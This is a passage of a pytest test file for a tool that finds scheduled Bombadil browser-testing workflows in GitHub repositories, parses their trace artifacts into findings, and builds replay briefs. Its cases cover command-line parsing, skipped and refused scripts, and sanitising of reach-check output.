    ingest([mirror], output_dir=out, github=GitHub(opener=gh), public_base_url="")
    assert bombadil_titles() == {"propB2"}


def test_with_no_repo_audit_run_the_fallback_bombadil_run_is_reused_and_replaced(
        quiet, memdb, tmp_path: Path) -> None:
    """With no finished repo-audit run, later ingests reuse the bombadil run, so a workflow's findings replace."""
    from sqlalchemy import select

    mirror = _two_workflow_mirror(tmp_path)
    out = tmp_path / "packs"
    gh = _MultiWorkflowGitHub({
        "bombadil-a.yml": {"run_id": 71, "conclusion": "failure", "trace_zip": _trace_zip("propA1")},
        "bombadil-b.yml": {"run_id": 72, "conclusion": "failure", "trace_zip": _trace_zip("propB1")},
    })
    first = ingest([mirror], output_dir=out, github=GitHub(opener=gh), public_base_url="")
    gh.states["bombadil-a.yml"] = {"run_id": 81, "conclusion": "success", "trace_zip": b""}
    gh.states["bombadil-b.yml"] = {"run_id": 82, "conclusion": "failure", "trace_zip": _trace_zip("propB2")}
    second = ingest([mirror], output_dir=out, github=GitHub(opener=gh), public_base_url="")

    assert second["run_id"] == first["run_id"]
    with memdb() as s:
        runs = s.execute(select(AuditRun).where(AuditRun.pipeline == "bombadil")).scalars().all()
        titles = {r.title for r in s.execute(
            select(FindingRecord).where(FindingRecord.source == "bombadil")).scalars()}
    assert len(runs) == 1
    assert titles == {"propB2"}


# --- a repo that runs Bombadil through its own script -------------------------------------------------------------

FIXTURES = Path(__file__).parent / "fixtures" / "bombadil"
SCRIPT_NIGHTLY = (FIXTURES / "script-nightly.yml").read_text()  # argus-mask#353's workflow
RUN_SH = (FIXTURES / "run.sh").read_text()  # and the script it runs
VIOLATED = (FIXTURES / "violated-0.8.jsonl").read_text()  # `bombadil trace --json` of a 0.8.1 run
CLEAN = (FIXTURES / "clean-0.8.jsonl").read_text()  # the same, from a walk that violated nothing
BINARY = b"BMBDTRC\x00\x01\x00\x02\x00"
REACH = "15 states: a clip playing 0, the credits open 1\nThe walk never saw a clip playing, so spec.ts did not test it\n"


def _script_mirror(tmp_path: Path, workflow: str = SCRIPT_NIGHTLY, script: str = RUN_SH) -> Mirror:
    root = tmp_path / "argus-mask"
    demo = root / "demo" / "bombadil"
    demo.mkdir(parents=True)
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".github" / "workflows" / "bombadil-nightly.yml").write_text(workflow)
    (demo / "run.sh").write_text(script)
    (demo / "spec.ts").write_text(
        'import { always } from "@antithesishq/bombadil";\n\nexport { noUncaughtExceptions } from "x";\n')
    return Mirror("argus-mask", "smk762/argus-mask", root)


def _artifact(**members: str | bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in members.items():
            zf.writestr({"trace": "trace.jsonl", "reach": "reach.txt"}.get(name, name), data)
    return buf.getvalue()


def _night(mirror: Mirror, artifact: bytes, tmp_path: Path) -> dict:
    return ingest([mirror], output_dir=tmp_path / "packs", github=GitHub(opener=_GitHub(artifact)),
                  public_base_url="")


def test_a_nightly_that_runs_bombadil_through_the_repos_script_is_found(tmp_path: Path) -> None:
    mirror = _script_mirror(tmp_path)
    assert parse_workflow(SCRIPT_NIGHTLY, "bombadil-nightly.yml") is None  # the workflow alone doesn't say
    (wf,) = discover(mirror.path)
    assert (wf.workdir, wf.script, wf.spec) == ("demo/bombadil", "run.sh", "demo/bombadil/spec.ts")
    assert wf.artifact_name == "bombadil-output" and wf.instrument == "inline"
    assert wf.build_steps == ["npm ci"] and wf.serve.startswith("./run.sh ")
    assert replay_command(wf, "bombadil-output/out") == (
        "bombadil browser test --headless --no-sandbox --instrument-javascript inline "
        "--reproduce bombadil-output/out http://127.0.0.1:4173/ spec.ts")


def test_the_nightly_uploads_its_trace_on_a_passing_night_too() -> None:
    """The comment above the workflow calls the trace its artifact: a green walk keeps it, not only a red one."""
    steps = yamlio.safe_load(SCRIPT_NIGHTLY)["jobs"]["bombadil"]["steps"]
    upload = next(s for s in steps if "upload-artifact" in str(s.get("uses") or "")
                  and s.get("with", {}).get("name") == "bombadil-output")
    gate = str(upload.get("if") or "")
    assert "failure()" not in gate and "${{ always() }}" in gate
    assert upload["with"]["path"] == "demo/bombadil/out" and upload["with"]["retention-days"] == 14


def test_a_reusable_nightly_reads_the_same_with_a_mirror(tmp_path: Path) -> None:
    text = (FIXTURES / "reusable-nightly.yml").read_text()  # argus-assay's
    wf = parse_workflow(text, "bombadil-nightly.yml", _script_mirror(tmp_path).path)
    assert wf is not None and wf == parse_workflow(text, "bombadil-nightly.yml")
    assert wf.spec == "web/bombadil/spec.ts" and wf.script == ""
    assert wf.time_limit == "45m"
    assert replay_command(wf) == ("bombadil browser test --headless --no-sandbox --reproduce bombadil-output "
                                  "http://127.0.0.1:4173/ bombadil/spec.ts")


@pytest.mark.parametrize(("run", "workdir", "found"), [
    ("bash demo/bombadil/run.sh", "", True),
    ("LIMIT=1m ./bombadil/run.sh  # the walk", "demo", True),
    ("cd demo/bombadil && ./run.sh", "", True),
    ("npm ci && ./run.sh", "demo/bombadil", True),
    ("make || ./run.sh", "demo/bombadil", True),
    ("echo start; ./run.sh | tee walk.log", "demo/bombadil", True),
    ("bash -euo pipefail -c 'cd demo && ./bombadil/run.sh'", "", True),
    # options that take a word, and "+" ones, come before the command or the script
    ("bash -O extglob -c 'cd demo && ./bombadil/run.sh'", "", True),
    ("bash +O extglob demo/bombadil/run.sh", "", True),
    ("bash -co pipefail 'cd demo && ./bombadil/run.sh'", "", True),
    ("bash +e demo/bombadil/run.sh", "", True),
    ("bash +o posix demo/bombadil/run.sh", "", True),
    ("npm ci \\\n  && ./run.sh", "demo/bombadil", True),
    ("cat <(./run.sh)", "demo/bombadil", True),
    # operators written against each other, and a file descriptor against its operator
    ("(cd /tmp && ls)>/dev/null; ./run.sh", "demo/bombadil", True),
    ("(cd demo)>/dev/null; ./bombadil/run.sh", "", False),
    ("make;>walk.log ./run.sh", "demo/bombadil", True),
    (">|walk.log ./run.sh", "demo/bombadil", True),
    ("2>/dev/null ./run.sh", "demo/bombadil", True),
    ("bash 2>&1 run.sh", "demo/bombadil", True),
    ("&>>walk.log ./run.sh", "demo/bombadil", True),
    ("make > >(tee log) 2>&1 && ./run.sh", "demo/bombadil", True),
    ("echo a#b \"2 > x\"; ./run.sh", "demo/bombadil", True),
    ("bash run.sh2>x", "demo/bombadil", False),  # no descriptor: the 2 is the word's
    ("echo hi >| ./run.sh", "demo/bombadil", False),
    ("echo hi # ; ./run.sh", "demo/bombadil", False),
    ("echo 'npm ci && ./run.sh'", "demo/bombadil", False),
    ("echo hi > ./run.sh", "demo/bombadil", False),
    ("run.sh", "demo/bombadil", False),  # looked up on PATH, not here
    ("../../demo/bombadil/run.sh", "demo/bombadil", False),
    ("./run.sh", "../argus-mask/demo/bombadil", False),
    ("./run.sh", "${{ matrix.dir }}", False),
    ("echo './run.sh", "demo/bombadil", False),
])
def test_only_a_script_the_step_starts_in_the_repo_is_read(
    tmp_path: Path, run: str, workdir: str, found: bool,
) -> None:
    workflow = json.dumps({"on": {"schedule": [{"cron": "1 1 * * *"}]}, "jobs": {
        "walk": {"steps": [{"run": run, **({"working-directory": workdir} if workdir else {})}]}}})
    wfs = discover(_script_mirror(tmp_path, workflow=workflow).path)
    assert [w.spec for w in wfs] == (["demo/bombadil/spec.ts"] if found else [])


def test_a_scheduled_workflow_that_runs_an_unrelated_script_is_not_bombadil(tmp_path: Path) -> None:
    # It sits beside a spec, and names the command only in a comment.
    mirror = _script_mirror(tmp_path, script="#!/bin/sh\n# npx bombadil browser test\nnpx bombadil trace --json out\n")
    assert discover(mirror.path) == []
    # and the real script on a pull request is not nightly
    (mirror.path / "demo" / "bombadil" / "run.sh").write_text(RUN_SH)
    (mirror.path / ".github" / "workflows" / "bombadil-nightly.yml").write_text(
        SCRIPT_NIGHTLY.replace("  schedule:\n    - cron: \"23 3 * * *\"\n", "  pull_request:\n"))
    assert discover(mirror.path) == []


@pytest.mark.parametrize("how", ["link", "link inside", "linked directory", "fifo", "too long"])
def test_a_script_that_is_linked_too_long_or_no_file_is_not_read(tmp_path: Path, how: str) -> None:
    mirror = _script_mirror(tmp_path)
    demo = mirror.path / "demo"
    script = demo / "bombadil" / "run.sh"
    if how == "too long":
        script.write_text(RUN_SH + "#" * MAX_SCRIPT_BYTES)
    elif how == "linked directory":
        demo.rename(tmp_path / "outside")
        demo.symlink_to(tmp_path / "outside")
    else:
        script.rename(tmp_path / "outside.sh")
        if how == "link":
            script.symlink_to(tmp_path / "outside.sh")
        elif how == "link inside":
            (demo / "real.sh").write_text(RUN_SH)
            script.symlink_to(demo / "real.sh")
        else:
            os.mkfifo(script)
    assert discover(mirror.path) == []


def _unrecognised(mirror: Mirror) -> list[str]:
    bad: list[str] = []
    assert discover(mirror.path, bad) == []
    return bad


@pytest.mark.parametrize("how", ["missing", "renamed", "link", "too long", "npm script", "variable"])
def test_a_nightly_whose_command_is_out_of_sight_is_reported(tmp_path: Path, how: str) -> None:
    mirror = _script_mirror(tmp_path)
    script = mirror.path / "demo" / "bombadil" / "run.sh"
    if how == "missing":
        script.unlink()
    elif how in {"renamed", "link"}:
        moved = script.rename(script.with_name("walk.sh"))
        if how == "link":
            script.symlink_to(moved)
    elif how == "too long":
        script.write_text(RUN_SH + "#" * MAX_SCRIPT_BYTES)
    else:
        script.write_text("npm run walk\n" if how == "npm script" else 'BIN=x\n"$BIN" browser test http://x\n')
    assert _unrecognised(mirror) == ["bombadil-nightly.yml"]


def _scheduled_workflow(tmp_path: Path, step: dict, job: str = "nightly", **job_keys: object) -> Mirror:
    """One scheduled job in a workflow whose own name says nothing, with "bombadil" in a comment."""
    root = tmp_path / "r"
    (root / ".github" / "workflows").mkdir(parents=True)
    text = json.dumps({"on": {"schedule": [{"cron": "1 1 * * *"}]}, "jobs": {job: {"steps": [step], **job_keys}}})
    (root / ".github" / "workflows" / "nightly.yml").write_text(f"# after bombadil\n{text}\n")
    return Mirror("r", "smk762/r", root)


@pytest.mark.parametrize("step", [
    {"name": "Bombadil", "run": "npm run walk"},
    {"run": "npm run test:bombadil"},
    {"run": "cd web\nCI=1 npx --yes @antithesishq/bombadil@0.8.1 browser test http://x"},
    {"run": "cd web && make -C arena arena-bombadil"},
    {"run": "\"$BOMBADIL\" browser test http://x"},
    {"run": "LIMIT=1m tests/bombadil/run.sh"},
    {"run": "ci/run-bombadil.sh"},
    {"uses": "actions/upload-artifact@abc", "with": {"name": "bombadil-output", "path": "out"}},
])
def test_a_scheduled_workflow_that_starts_bombadil_is_reported_whatever_its_file_is_called(
    tmp_path: Path, step: dict,
) -> None:
    assert _unrecognised(_scheduled_workflow(tmp_path, step)) == ["nightly.yml"]


def test_a_job_called_bombadil_or_calling_its_workflow_is_reported(tmp_path: Path) -> None:
    assert _unrecognised(_scheduled_workflow(tmp_path / "a", {"run": "npm run walk"}, job="bombadil")) == ["nightly.yml"]
    assert _unrecognised(_scheduled_workflow(
        tmp_path / "b", {}, uses="./.github/workflows/walk-bombadil.yaml")) == ["nightly.yml"]


@pytest.mark.parametrize("step", [
    {"run": "npm test"},
    {"run": "# npm run bombadil\nnpm test"},
    {"run": "npm test -- --exclude bombadil"},
    {"run": "echo npm run bombadil"},
    {"run": "npm install @antithesishq/bombadil@latest"},
    {"run": "make -C tests/bombadil lint"},
    {"run": "gh issue list --label bombadil | wc -l"},
    {"name": "Delete old Bombadil traces", "run": "rm -rf bombadil-output && ci/clean-bombadil-output.sh"},
    {"uses": "actions/download-artifact@abc", "with": {"name": "bombadil-output"}},
])
def test_a_scheduled_workflow_that_only_mentions_bombadil_is_not_reported(tmp_path: Path, step: dict) -> None:
    assert _unrecognised(_scheduled_workflow(tmp_path, step)) == []


def test_a_bombadil_workflow_that_is_not_scheduled_is_not_reported(tmp_path: Path) -> None:
    mirror = _script_mirror(tmp_path, workflow="on: pull_request\njobs:\n  bombadil:\n    steps:\n      - run: ./x.sh\n")
    assert _unrecognised(mirror) == []


def test_a_violation_in_a_0_8_trace_is_a_finding_with_its_replay(quiet, memdb, tmp_path: Path) -> None:
    mirror = _script_mirror(tmp_path)
    result = _night(mirror, _artifact(out=BINARY, trace=CLEAN + VIOLATED), tmp_path)
    assert result["errors"] == [] and result["skipped"] == []
    (row,) = result["findings"]
    assert row == {"repo": "argus-mask", "workflow": "bombadil-nightly.yml", "title": "noUncaughtExceptions",
                   "severity": "HIGH", "file": "demo/bombadil/spec.ts", "line": 3}
    (pack_id,) = result["packs"]
    brief = AgentCodingPack.from_dict(load_pack(tmp_path / "packs", pack_id), fallback_id=pack_id).to_brief_md()
    assert "--instrument-javascript inline --reproduce bombadil-output/out" in brief
    assert "./run.sh (it builds, serves and walks the site" in brief


def test_a_walk_that_only_missed_a_state_is_reported_as_that(quiet, memdb, tmp_path: Path) -> None:
    mirror = _script_mirror(tmp_path)
    result = _night(mirror, _artifact(out=BINARY, trace=CLEAN, reach=REACH), tmp_path)
    (row,) = result["findings"]
    assert (row["title"], row["severity"], row["file"]) == ("reachCheck", "MEDIUM", "demo/bombadil/spec.ts")
    (pack_id,) = result["packs"]
    brief = AgentCodingPack.from_dict(load_pack(tmp_path / "packs", pack_id), fallback_id=pack_id).to_brief_md()
    assert "No property was violated" in brief and "never saw a clip playing" in brief
    assert "Bombadil violated" not in brief and "Replay: ./run.sh" in brief
    # A violation is the finding when there is one, whatever the reach check said.
    both = _night(mirror, _artifact(out=BINARY, trace=VIOLATED, reach=REACH), tmp_path)
    assert [f["title"] for f in both["findings"]] == ["noUncaughtExceptions"]


@pytest.mark.parametrize("artifact", [
    {"trace": CLEAN, "reach": REACH},  # the reach check failed: the script is run again
    {"trace": VIOLATED},  # a violation, with no spec to replay: the same
])
def test_a_scripts_replay_names_the_directory_it_is_run_from(
        quiet, memdb, tmp_path: Path, artifact: dict[str, str]) -> None:
    """The finding's file is repo-relative and ``./run.sh`` is not: the brief has to say where it starts."""
    mirror = _script_mirror(tmp_path, script='bombadil browser test http://127.0.0.1:4173/ "$SPEC"\n')
    result = _night(mirror, _artifact(out=BINARY, **artifact), tmp_path)
    (row,) = result["findings"]
    assert row["file"] == "demo/bombadil/run.sh"
    (pack_id,) = result["packs"]
    brief = AgentCodingPack.from_dict(load_pack(tmp_path / "packs", pack_id), fallback_id=pack_id).to_brief_md()
    assert "Replay: ./run.sh (from `demo/bombadil`)" in brief


def test_what_the_reach_check_printed_is_cut_and_put_on_one_line(tmp_path: Path) -> None:
    (wf,) = discover(_script_mirror(tmp_path).path)
    gh = GitHub(opener=_GitHub(_artifact(trace=CLEAN, reach="a\x1b[2J\n```\n" + "x" * 100_000)))
    outcome = fetch_outcome(gh, "smk762/argus-mask", wf)
    assert outcome is not None and outcome.reach.startswith("a [2J ``` x") and len(outcome.reach) <= MAX_REACH_BYTES


@pytest.mark.parametrize(("artifact", "reason"), [
    (_artifact(out=BINARY), "only a binary trace"),  # argus-mask's artifact as #353 leaves it
    (_artifact(out=BINARY, reach=REACH), "only a binary trace"),
    (_artifact(out=BINARY, trace=CLEAN), "no violation in its trace"),
    (_artifact(log="x"), "failed with no trace"),
])
def test_a_failed_run_whose_artifact_says_too_little_is_skipped_with_the_reason(
    quiet, memdb, tmp_path: Path, artifact: bytes, reason: str,
) -> None:
    result = _night(_script_mirror(tmp_path), artifact, tmp_path)
    assert result["findings"] == [] and result["packs"] == [] and result["cleared"] == []
    assert [reason in row["reason"] for row in result["skipped"]] == [True]


NEGATED_UPLOAD = """\
name: nightly
on:
  schedule:
    - cron: "0 3 * * *"
jobs:
  walk:
    runs-on: ubuntu-latest
    steps:
      - run: make lint
      - uses: actions/upload-artifact@v4
        with:
          name: lint-output
          path: |
            build/**
            !bombadil/**
"""


def test_an_upload_that_excludes_bombadil_is_not_a_bombadil_nightly(tmp_path: Path) -> None:
    """A negated path (``!bombadil/**``) excludes the mention, so the workflow is not a Bombadil nightly."""
    root = tmp_path / "repo"
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".github" / "workflows" / "nightly.yml").write_text(NEGATED_UPLOAD)
    unreadable: list[str] = []
    assert discover(root, unreadable) == []
    assert unreadable == []
